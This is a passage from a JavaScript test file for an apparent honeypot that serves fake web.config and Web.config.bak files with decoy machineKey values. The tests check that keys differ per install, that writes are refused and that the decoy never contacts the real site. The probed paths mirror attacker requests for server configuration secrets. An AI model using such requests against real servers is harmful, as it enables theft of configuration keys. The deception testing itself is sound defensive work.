  e2.HONEY_SECRET = 'another-install';
  const elsewhere = await (await call(e2, '/web.config', '97.0.0.5')).text();
  ok('machine keys differ between installs',
    /validationKey="[A-F0-9]+"/.exec(elsewhere)[0] !== /validationKey="[A-F0-9]+"/.exec(xml)[0]);

  e = mk('block');
  r = await call(e, '/Web.config.bak', '97.0.0.6');
  ok('the backup copy answers too, whatever the letter case', r.status === 200 && (await r.text()).includes('<machineKey'));
  ok('a write to the web.config decoy is refused', (await call(e, '/web.config', '97.0.0.7', { method: 'POST' })).status === 405);
  const before = originCalls;
  await call(e, '/web.config', '97.0.0.8');
  ok('the web.config decoy never asks the site', originCalls === before);
}

process.exit(fail ? 1 : 0);
